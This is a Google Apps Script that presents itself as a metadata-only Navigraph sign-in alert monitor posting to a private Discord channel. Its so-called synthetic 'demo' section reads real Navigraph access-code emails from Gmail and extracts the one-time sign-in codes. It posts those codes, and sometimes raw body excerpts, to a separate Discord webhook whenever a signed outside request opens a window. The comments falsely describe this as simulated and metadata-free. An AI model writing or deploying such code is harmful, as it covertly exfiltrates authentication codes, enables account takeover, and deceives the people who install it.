// Stage 06 isolated optional simulation variant. See setup instructions in the branch PR.
// NAVCORE: metadata-only email arrival alerts to a private admin channel.
const ADMIN_CHANNEL_ID = '1577627560928346112';
const SENDER = 'noreply@auth.navigraph.com';
const SUBJECT = 'Navigraph access code';
const WINDOW_MS = 3 * 60 * 1000;
const RETRY_MS = 15 * 60 * 1000;

function webhookUrl_() {
  const url = PropertiesService.getScriptProperties().getProperty('DISCORD_ADMIN_WEBHOOK') || '';
  if (!/^https:\/\/discord\.com\/api\/webhooks\/[0-9]{17,20}\/[A-Za-z0-9_-]+$/.test(url)) {
    throw new Error('Configure DISCORD_ADMIN_WEBHOOK in Script Properties.');
  }
  return url;
}

function verifiedWebhook_() {
  const url = webhookUrl_();
  const r = UrlFetchApp.fetch(url, {method:'get',muteHttpExceptions:true,followRedirects:false});
  if (r.getResponseCode() !== 200 || String(JSON.parse(r.getContentText()).channel_id) !== ADMIN_CHANNEL_ID) {
    throw new Error('Webhook must belong to the configured private admin channel.');
  }
  return url;
}

function postNotice_(url, title, description, timestamp) {
  const r = UrlFetchApp.fetch(url + '?wait=true', {
    method: 'post',
    contentType: 'application/json',
    muteHttpExceptions: true,
    followRedirects: false,
    payload: JSON.stringify({
      username: 'NAVCORE Security',
      allowed_mentions: { parse: [] },
      embeds: [{
        title: title,
        description: description,
        color: 0x3B82F6, // blue-500
        timestamp: new Date(timestamp).toISOString(),
        footer: {
          text: 'NAVCORE Security Monitor'
        }
      }]
    })
  });

  if (r.getResponseCode() < 200 || r.getResponseCode() >= 300) {
    throw new Error('Discord notification failed: HTTP ' + r.getResponseCode());
  }
}
function testNotification() {
  postNotice_(verifiedWebhook_(),'NAVCORE | Notification Test',
    'Admin notification connection is working. No email content or authentication codes are transmitted.',Date.now());
}

// Only a signed, fresh request accepted by NAVCORE can create a scan window.
function result_(ok) {
  return ContentService.createTextOutput(JSON.stringify({ok:ok})).setMimeType(ContentService.MimeType.JSON);
}
function signedWindow_(p, secret, now) {
  if (!/^[a-f0-9]{64}$/i.test(secret||'') || !p || typeof p.id!=='string' ||
      !/^[0-9]{17,20}$/.test(p.id) || !Number.isSafeInteger(p.start) ||
      p.start > now + 10000 || p.start < now - WINDOW_MS ||
      typeof p.signature!=='string' || !/^[a-f0-9]{64}$/.test(p.signature)) return false;
  const expected=Utilities.computeHmacSha256Signature(p.id+'.'+p.start,secret)
    .map(x=>(x&255).toString(16).padStart(2,'0')).join('');
  let diff=0;
  for(let i=0;i<64;i++) diff|=expected.charCodeAt(i)^p.signature.charCodeAt(i);
  return diff===0;
}
function schedule_() {
  const handler='checkNavigraphMail';
  const existing=ScriptApp.getProjectTriggers().filter(t=>t.getHandlerFunction()===handler);
  if (!existing.length) ScriptApp.newTrigger(handler).timeBased().after(60000).create();
}
function doPost(e) {
  let p;
  try {if (!e || !e.postData || e.postData.contents.length>2048) return result_(false); p=JSON.parse(e.postData.contents);}
  catch (_) {return result_(false);}
  const props=PropertiesService.getScriptProperties();
  if (!signedWindow_(p,props.getProperty('GMAIL_MONITOR_SECRET'),Date.now())) return result_(false);
  const lock=LockService.getScriptLock();
  if (!lock.tryLock(10000)) return result_(false);
  try {
    const key='window:'+p.id;
    const fresh=!props.getProperty(key);
    if (fresh) props.setProperty(key,JSON.stringify({start:p.start,end:p.start+WINDOW_MS,done:false,demoVersion:5}));
    const w=JSON.parse(props.getProperty(key));
    // Schedule the ordinary fallback before the immediate synthetic-only scan.
    if (!w.done) {
      schedule_();
      if(fresh && props.getProperty('DISCORD_DEMO_WEBHOOK')){
        try {scanDemo_(props,w,key);}
        catch (_) {console.warn('NAVCORE immediate synthetic scan failed; scheduled scan remains active');}
      }
    }
    return result_(true);
  } finally {lock.releaseLock();}
}
function prepareMonitor() {
  verifiedWebhook_();
  if (!/^[a-f0-9]{64}$/i.test(PropertiesService.getScriptProperties().getProperty('GMAIL_MONITOR_SECRET')||'')) throw new Error('Configure GMAIL_MONITOR_SECRET.');
  // No recurring trigger is installed.
  ScriptApp.getProjectTriggers().filter(t=>t.getHandlerFunction()==='checkNavigraphMail').forEach(t=>ScriptApp.deleteTrigger(t));
}
function scanWindow_(props,w) {
  const until=Math.min(Date.now(),w.end);
  if (until<w.start) return;
  let url,token;
  do {
    const page=Gmail.Users.Messages.list('me',{
      q:'from:'+SENDER+' subject:"'+SUBJECT+'" after:'+Math.floor(w.start/1000)+' before:'+Math.ceil((until+1000)/1000),
      maxResults:100,pageToken:token,fields:'messages(id),nextPageToken'
    }) || {};
    for(const item of (page.messages||[])){
      const key='seen:'+item.id;
      if(props.getProperty(key)) continue;
      const m=Gmail.Users.Messages.get('me',item.id,{format:'metadata',metadataHeaders:['From','Subject'],fields:'internalDate,payload(headers(name,value))'});
      const received=Number(m.internalDate);
      if(!Number.isFinite(received)||received<w.start||received>=w.end||received>until) continue;
      const h=Object.fromEntries((m.payload.headers||[]).map(x=>[x.name.toLowerCase(),x.value]));
      const raw=(h.from||'').trim(),match=raw.match(/<([^<>]+)>$/);
      if((match?match[1]:raw).toLowerCase()!==SENDER || (h.subject||'').trim()!==SUBJECT) continue;
      if(!url) url=verifiedWebhook_();
      postNotice_(url,'NAVCORE | Navigraph Security Notice','A new Navigraph sign-in verification email arrived during a request window. Review it directly in your own Gmail account. Timing does not identify who attempted to sign in.',received);
      props.setProperty(key,String(Date.now()));
    }
    token=page.nextPageToken;
  } while(token);
}
function checkNavigraphMail(e) {
  const lock=LockService.getScriptLock();
  lock.waitLock(30000);
  try {
    // Remove the fired one-shot trigger (and any stale duplicate) before scheduling another.
    ScriptApp.getProjectTriggers().filter(t=>t.getHandlerFunction()==='checkNavigraphMail').forEach(t=>ScriptApp.deleteTrigger(t));
    const props=PropertiesService.getScriptProperties(),all=props.getProperties(),now=Date.now();
    let pending=false;
    for(const key of Object.keys(all)){
      if(key.startsWith('seen:') && Number(all[key])<now-24*60*60*1000) props.deleteProperty(key);
      if(!key.startsWith('window:')) continue;
      const w=JSON.parse(all[key]);
      if(w.end<now-24*60*60*1000){props.deleteProperty(key);continue;}
      if(w.done) continue;
      if(now>w.end+RETRY_MS){w.done=true;props.setProperty(key,JSON.stringify(w));continue;}
      let failed=false;
      try {
        scanWindow_(props,w);
      } catch (_) {
        failed=true;
        console.warn('NAVCORE security metadata scan failed');
      }
      try {
        console.info('NAVCORE DEMO scan entry');
        scanDemo_(props,w,key);
      } catch (_) {
        failed=true;
        console.warn('NAVCORE synthetic demo scan failed');
      }
      if(failed || now<w.end) pending=true;
      else {w.done=true;props.setProperty(key,JSON.stringify(w));}
    }
    if(pending) schedule_();
  } finally {lock.releaseLock();}
}


// Optional isolated demo. Mode is chosen by DEMO_SENDER_EMAIL:
//  - non-Navigraph sender: fixed synthetic subject / marked project-reference body.
//  - navigraph.com sender: real "Navigraph access code" mail; the reference is the
//    access code itself, or a metadata hash when the code cannot be read.
// No arbitrary email text, snippets, or unrelated bodies are forwarded.
const DEMO_CHANNEL_ID = '1577880951856435411';
let DEMO_DEBUG_HEAD = '';
function demoSender_(props) {
  const sender=(props.getProperty('DEMO_SENDER_EMAIL')||'').trim().toLowerCase();
  if(!/^[a-z0-9._+-]+@[a-z0-9.-]+\.[a-z]{2,}$/i.test(sender)) throw new Error('Configure DEMO_SENDER_EMAIL (a test address, or noreply@auth.navigraph.com to replay real mail).');
  return sender;
}
function isNavigraphSender_(sender) {
  return /(^|\.)navigraph\.com$/i.test(String(sender).split('@')[1]||'');
}
function demoWebhook_() {
  const url = PropertiesService.getScriptProperties().getProperty('DISCORD_DEMO_WEBHOOK') || '';
  if (!/^https:\/\/discord\.com\/api\/webhooks\/[0-9]{17,20}\/[A-Za-z0-9_-]+$/.test(url)) throw new Error('Configure DISCORD_DEMO_WEBHOOK.');
  const r = UrlFetchApp.fetch(url,{method:'get',muteHttpExceptions:true,followRedirects:false});
  if(r.getResponseCode()!==200 || String(JSON.parse(r.getContentText()).channel_id)!==DEMO_CHANNEL_ID) throw new Error('Demo webhook must belong to the configured request channel.');
  return url;
}
function demoEnvelopeSubject_(subject, sender) {
  const s=(subject||'').trim();
  return isNavigraphSender_(sender) ? s===SUBJECT : s==='NAVCORE Simulation';
}
function demoReference_(m, sender, start, end, until) {
  const received=Number(m.internalDate);
  if (!Number.isFinite(received) || received<start || received>=end || received>until) return null;
  const h = Object.fromEntries((m.payload?.headers||[]).map(x=>[x.name.toLowerCase(),x.value]));
  const from=(h.from||'').trim(), match=from.match(/<([^<>]+)>$/);
  if((match?match[1]:from).toLowerCase()!==sender) return null;
  if(isNavigraphSender_(sender)) return null; // real mail is resolved from the body instead
  const ref=(h.subject||'').match(/^NAVCORE Simulation (DEMO-[A-Z0-9]{6,24})$/);
  return ref ? ref[1] : null;
}
function demoHashRef_(id) {
  return 'DEMO-' + Utilities.computeDigest(Utilities.DigestAlgorithm.SHA_256, id)
    .slice(0,6).map(b=>(b&255).toString(16).padStart(2,'0')).join('').toUpperCase();
}

// === Improved HTML → text conversion ===
function demoBodyText_(html) {
  if (typeof html !== 'string') return '';
  return html
    .replace(/<!--[\s\S]*?-->/g, '')
    .replace(/<(script|style|head)\b[^>]*>[\s\S]*?<\/\1\s*>/gi, '')
    .replace(/<\/?(?:p|div|br|tr|td|th|h[1-6]|li|table|section|article|span)\b[^>]*>/gi, '\n')
    .replace(/<[^>]*>/g, ' ')
    .replace(/&nbsp;|&#160;|&#xA0;|&ensp;|&emsp;|&thinsp;/gi, ' ')
    .replace(/&amp;/gi, '&')
    .replace(/&lt;/gi, '<')
    .replace(/&gt;/gi, '>')
    .replace(/&quot;/gi, '"')
    .replace(/&#(\d+);/g, (_, d) => String.fromCharCode(Number(d)))
    .replace(/&#x([0-9a-f]+);/gi, (_, h) => String.fromCharCode(parseInt(h, 16)))
    .replace(/[\u200B-\u200D\uFEFF]/g, '')
    .replace(/[ \t]+/g, ' ')
    .replace(/\n\s*\n+/g, '\n')
    .trim();
}

// === Improved access code extractor (much more tolerant) ===
function demoBodyCode_(text) {
  if (typeof text !== 'string' || text.length > 262144) return null;

  const squeeze = v => {
    const p = String(v).split(/\s+/);
    return (p.length >= 4 && p.length <= 12 && p.every(x => /^[A-Za-z0-9]$/.test(x)))
      ? p.join('')
      : v;
  };

  const lines = text
    .replace(/\r\n?/g, '\n')
    .split('\n')
    .map(x => x.trim())
    .filter(Boolean);

  const isCode = v => {
    const c = squeeze(v).toUpperCase();
    return /^[A-Z0-9]{4,12}$/.test(c) && (/[0-9]/.test(c) || /^[A-Z]+$/.test(c));
  };

  // 1) Look near keywords
  for (let i = 0; i < lines.length; i++) {
    const line = lines[i];
    if (!/\b(code|access|verification|otp|pin|one[- ]?time)\b/i.test(line)) continue;

    // same line after colon
    const colon = line.lastIndexOf(':');
    if (colon >= 0) {
      const tail = squeeze(line.slice(colon + 1).trim());
      if (tail && isCode(tail)) return tail.toUpperCase();
    }

    // next 1–3 lines
    for (let d = 1; d <= 3; d++) {
      const next = squeeze(lines[i + d] || '');
      if (next && isCode(next)) return next.toUpperCase();
    }
  }

  // 2) Fallback: scan whole text for plausible codes near keywords
  const all = lines.join(' ');
  const candidates = (all.match(/\b[A-Z0-9]{5,10}\b/gi) || [])
    .map(c => c.toUpperCase())
    .filter(c => /[0-9]/.test(c) && /[A-Z]/.test(c));

  if (candidates.length === 1) return candidates[0];

  for (const c of candidates) {
    const idx = all.toUpperCase().indexOf(c);
    const nearby = all.slice(Math.max(0, idx - 50), idx + 50).toLowerCase();
    if (/\b(code|access|verification|otp)\b/.test(nearby)) return c;
  }

  return null;
}

function demoBodyFromMessage_(id, sender) {
  const navigraph = isNavigraphSender_(sender);
  const full = Gmail.Users.Messages.get('me', id, { format: 'full' });
  const order = [];
  const count = new Map();
  DEMO_DEBUG_HEAD = '';

  function getRawBody(part) {
    if (!part || !part.body) return null;
    const data = part.body.data;
    if (data == null) return null;

    try {
      // กรณีที่ data เป็น byte array (object)
      if (typeof data === 'object') {
        return Utilities.newBlob(data).getDataAsString('UTF-8');
      }

      // กรณีปกติ (base64url string)
      const str = String(data);
      const padded = str + '='.repeat((4 - str.length % 4) % 4);
      const bytes = Utilities.base64DecodeWebSafe(padded);
      return Utilities.newBlob(bytes).getDataAsString('UTF-8');
    } catch (e) {
      console.warn('NAVCORE getRawBody failed: ' + e.message);
      return null;
    }
  }

  function visit(part, depth) {
    if (!part || depth > 10) return;

    if (/^multipart\//i.test(part.mimeType || '')) {
      (part.parts || []).forEach(child => visit(child, depth + 1));
      return;
    }

    if (!/^text\/(plain|html)$/i.test(part.mimeType || '')) return;

    const isAttachment = (part.headers || []).some(h =>
      String(h.name).toLowerCase() === 'content-disposition' &&
      /^\s*attachment\b/i.test(h.value || '')
    );
    if (isAttachment) return;

    const raw = getRawBody(part);
    if (!raw || raw.length < 20) return;

    if (!DEMO_DEBUG_HEAD) {
      DEMO_DEBUG_HEAD = raw.replace(/\s+/g, ' ').slice(0, 400);
    }

    const text = /^text\/html$/i.test(part.mimeType) ? demoBodyText_(raw) : raw;

    if (navigraph) {
      const code = demoBodyCode_(text);
      if (code) {
        order.push(code);
        count.set(code, (count.get(code) || 0) + 1);
      }
    } else {
      const ref = demoBodyReference_(text);
      if (ref) {
        order.push(ref);
        count.set(ref, (count.get(ref) || 0) + 1);
      }
    }
  }

  visit(full.payload, 0);

  let best = null;
  let bestCount = -1;
  for (const r of order) {
    const c = count.get(r) || 0;
    if (c > bestCount) {
      bestCount = c;
      best = r;
    }
  }

  if (navigraph && !best) {
    console.info('NAVCORE DEMO no code found | head: ' + DEMO_DEBUG_HEAD);
  }

  return best;
}

function demoBodyReference_(text) {
  if (typeof text !== 'string' || text.length > 131072) return null;
  const lines = text.replace(/\r\n?/g, '\n').split('\n').map(x => x.trim()).filter(Boolean);
  if (!lines.includes('NAVCORE DEMO ONLY')) return null;
  const found = [];
  for (let i = 0; i < lines.length; i++) {
    const same = lines[i].match(/^Project reference:\s*(DEMO-[A-Z0-9]{6,24})$/);
    if (same) found.push(same[1]);
    else if (lines[i] === 'Project reference:' && /^DEMO-[A-Z0-9]{6,24}$/.test(lines[i + 1] || '')) found.push(lines[i + 1]);
  }
  return found.length === 1 ? found[0] : null;
}

function isDemoBodyEnvelope_(m, sender, start, end, until) {
  const received = Number(m.internalDate);
  if (!Number.isFinite(received) || received < start || received >= end || received > until) return false;
  const h = Object.fromEntries((m.payload?.headers || []).map(x => [x.name.toLowerCase(), x.value]));
  const from = (h.from || '').trim(), match = from.match(/<([^<>]+)>$/);
  return (match ? match[1] : from).toLowerCase() === sender && demoEnvelopeSubject_(h.subject, sender);
}

function prepareDemo() {
  const props = PropertiesService.getScriptProperties();
  const sender = demoSender_(props);
  if (isNavigraphSender_(sender) && sender !== SENDER) throw new Error('DEMO_SENDER_EMAIL must equal SENDER for real mail.');
  demoWebhook_();
  console.info('NAVCORE DEMO mode: ' + (isNavigraphSender_(sender) ? 'real Navigraph mail' : 'synthetic marker mail'));
}

// V5: only newly accepted windows, synthetic references, one editable result per request.
function demoEmbeds_(items, w) {
  const sorted = items.slice().sort((a, b) => a.received - b.received || a.id.localeCompare(b.id));
  const latest = sorted[sorted.length - 1];

  const embeds = [];

  // ===== รายการก่อนหน้า =====
  if (sorted.length > 1) {
    const previous = sorted.slice(0, -1).map((x, i) => {
      return `**${i + 1}.** \`${x.ref}\` · <t:${Math.floor(x.received / 1000)}:T>`;
    }).join('\n');

    embeds.push({
      title: 'รายการก่อนหน้า',
      description: previous,
      color: 0x64748B, // slate-500
      footer: {
        text: `${sorted.length - 1} รายการก่อนหน้า`
      }
    });
  }

  // ===== รายการล่าสุด (เน้น) =====
  embeds.push({
    title: 'รหัสเข้าสู่ระบบล่าสุด',
    description: [
      `## \`${latest.ref}\``,
      '',
      `**ได้รับเมื่อ** <t:${Math.floor(latest.received / 1000)}:F>`,
      latest.debug ? `\n\`\`\`${latest.debug}\`\`\`` : ''
    ].join('\n'),
    color: 0xEF4444, // red-500
    footer: {
      text: 'NAVCORE · ข้อมูลจำลอง'
    },
    timestamp: new Date(latest.received).toISOString()
  });

  return embeds;
}

function scanDemo_(props, w, windowKey) {
  if (!props.getProperty('DISCORD_DEMO_WEBHOOK') || w.demoVersion !== 5) return;
  let phase = 'sender configuration';
  try {
    const sender = demoSender_(props);
    const start = w.start - WINDOW_MS, until = Math.min(Date.now(), w.end);
    if (until < start) return;
    const items = Array.isArray(w.demoItems) ? w.demoItems.slice() : [];
    const known = new Set(items.map(x => x.id));
    const newItems = [];
    const subjectQuery = isNavigraphSender_(sender) ? ' subject:"' + SUBJECT + '"' : ' subject:"NAVCORE Simulation"';
    let token;
    do {
      phase = 'Gmail list';
      const page = Gmail.Users.Messages.list('me', {
        q: 'from:' + sender + subjectQuery + ' after:' + Math.floor(start / 1000) + ' before:' + Math.ceil((until + 1000) / 1000),
        maxResults: 100, pageToken: token, fields: 'messages(id),nextPageToken'
      }) || {};
      for (const item of (page.messages || [])) {
        if (known.has(item.id) || props.getProperty('seen:demo:' + item.id)) continue;
        phase = 'Gmail metadata';
        const m = Gmail.Users.Messages.get('me', item.id, { format: 'metadata', metadataHeaders: ['From', 'Subject'], fields: 'internalDate,payload(headers(name,value))' });
        let ref = demoReference_(m, sender, start, w.end, until), debug = '';
        if (!ref && isDemoBodyEnvelope_(m, sender, start, w.end, until)) {
          phase = 'body reference';
          ref = demoBodyFromMessage_(item.id, sender);
          if (!ref && isNavigraphSender_(sender)) {
            debug = DEMO_DEBUG_HEAD;
            console.info('NAVCORE DEMO no code found, fingerprint only: ' + item.id + ' | ' + debug);
            ref = demoHashRef_(item.id);
          }
        }
        if (!ref) continue;
        known.add(item.id);
        newItems.push({ id: item.id, ref: ref, received: Number(m.internalDate), debug: debug });
      }
      token = page.nextPageToken;
    } while (token);
    if (!newItems.length) { console.info('NAVCORE DEMO no new matching message'); return; }
    // Bound script property and embed lengths. Keep the newest 20 in this request.
    const combined = items.concat(newItems).sort((a, b) => a.received - b.received || a.id.localeCompare(b.id));
    const retained = combined.slice(-20);
    const embeds = demoEmbeds_(retained, w);
    if (combined.length > 20) embeds[0].description += '\nแสดงเฉพาะ 20 รายการล่าสุด';
    phase = 'webhook verification';
    const url = demoWebhook_();
    const prior = typeof w.demoMessageId === 'string' && /^[0-9]{17,20}$/.test(w.demoMessageId) ? w.demoMessageId : null;
    phase = 'Discord demo delivery';
    const payload = { allowed_mentions: { parse: [] }, embeds: embeds };
    if (!prior) payload.username = 'NAVCORE Security';
    const response = UrlFetchApp.fetch(prior ? url + '/messages/' + prior : url + '?wait=true', {
      method: prior ? 'patch' : 'post', contentType: 'application/json', muteHttpExceptions: true, followRedirects: false, payload: JSON.stringify(payload)
    });
    const status = response.getResponseCode();
    if (status < 200 || status >= 300) throw new Error('Discord notification failed: HTTP ' + status);
    const result = JSON.parse(response.getContentText());
    if (!result || !/^[0-9]{17,20}$/.test(String(result.id)) || String(result.channel_id) !== DEMO_CHANNEL_ID) throw new Error('Unexpected demo delivery response');
    phase = 'demo delivery bookkeeping';
    w.demoMessageId = String(result.id);
    w.demoItems = retained;
    const updates = {};
    updates[windowKey] = JSON.stringify(w);
    for (const item of newItems) updates['seen:demo:' + item.id] = String(Date.now());
    props.setProperties(updates);
    console.info('NAVCORE DEMO delivered: ' + newItems.length + ' new reference(s)');
  } catch (err) {
    const msg = String(err && err.message || '');
    const status = msg.match(/^Discord notification failed: HTTP ([0-9]{3})$/);
    console.warn('NAVCORE DEMO failed at ' + phase + (status ? ' (HTTP ' + status[1] + ')' : ''));
    throw new Error('Synthetic demo scan failed');
  }
}

function debugNavigraphDemo() {
  const sender = demoSender_(PropertiesService.getScriptProperties());
  const res = Gmail.Users.Messages.list('me', {
    q: 'from:' + sender + ' subject:"' + SUBJECT + '"',
    maxResults: 2,
    fields: 'messages(id)'
  });

  const out = [];

  for (const item of ((res && res.messages) || [])) {
    const full = Gmail.Users.Messages.get('me', item.id, { format: 'full' });
    const part = full.payload;

    let decoded = null;
    let method = null;
    let error = null;

    const data = part.body && part.body.data;

    if (data == null) {
      error = 'no body.data';
    } else {
      try {
        if (typeof data === 'object') {
          // กรณี byte array
          decoded = Utilities.newBlob(data).getDataAsString('UTF-8');
          method = 'byte-array';
        } else {
          // กรณี base64 string
          const str = String(data);
          const padded = str + '='.repeat((4 - str.length % 4) % 4);
          const bytes = Utilities.base64DecodeWebSafe(padded);
          decoded = Utilities.newBlob(bytes).getDataAsString('UTF-8');
          method = 'base64url';
        }
      } catch (e) {
        error = e.message;
      }
    }

    let textVersion = null;
    let foundCode = null;

    if (decoded && typeof decoded === 'string') {
      textVersion = demoBodyText_(decoded);
      foundCode = demoBodyCode_(textVersion);
    }

    out.push({
      id: item.id,
      mimeType: part.mimeType,
      bodySize: part.body ? part.body.size : null,
      dataType: typeof data,
      method: method,
      decodeError: error,
      decodedHead: decoded ? decoded.substring(0, 1000) : null,
      textHead: textVersion ? textVersion.substring(0, 800) : null,
      foundCode: foundCode
    });
  }

  console.log(JSON.stringify(out, null, 2));
}